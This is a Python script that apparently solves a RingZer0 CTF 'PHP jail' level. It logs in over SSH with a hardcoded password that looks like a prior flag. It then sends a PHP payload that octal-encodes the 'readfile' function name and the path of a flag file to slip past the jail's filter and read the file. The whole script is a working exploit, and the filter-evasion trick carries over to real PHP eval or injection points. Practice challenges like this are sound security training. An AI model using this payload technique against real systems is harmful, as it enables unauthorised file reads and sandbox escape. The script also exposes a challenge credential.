#!/usr/bin/env python3
import re
import secrets
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10224
USER = "level2"
PASSWORD = "FLAG-sW66QEY4y6724723c7w1i0oMt179E75y"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def octal_php(s, transport=False):
    slash = "\\\\" if transport else "\\"
    return "".join(f"{slash}{ord(ch):03o}" for ch in s)


FUNC = "readfile"
PATH = "/home/level2/flag.txt"
PAYLOAD = f'$f="{octal_php(FUNC, transport=True)}";$f("{octal_php(PATH, transport=True)}");'


def read_until(chan, needles, timeout=20):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        if chan.recv_ready():
            chunk = chan.recv(4096)
            if not chunk:
                break
            buf += chunk
            text = buf.decode("utf-8", "replace")
            if any(n in text for n in needles):
                return text
        else:
            time.sleep(0.05)
    return buf.decode("utf-8", "replace")


def send(chan, line):
    chan.send(line + "\n")


def main():
    nonce = "VERIFY-phpjail2-" + secrets.token_hex(8)
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=10,
    )
    chan = client.invoke_shell(width=160, height=40)
    banner = read_until(chan, ["Your input:"], 20)
    send(chan, PAYLOAD)
    output = read_until(chan, ["Your input:"], 20)
    send(chan, "exit")
    client.close()

    print(f"NONCE={nonce}")
    print(f"PAYLOAD={PAYLOAD}")
    print("BANNER_BEGIN")
    print(banner)
    print("BANNER_END")
    print("OUTPUT_BEGIN")
    print(output)
    print("OUTPUT_END")
    match = FLAG_RE.search(output)
    if not match:
        return 1
    print(f"FLAG={match.group(0)}")
    print(f"REPRODUCED_NONCE={nonce}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
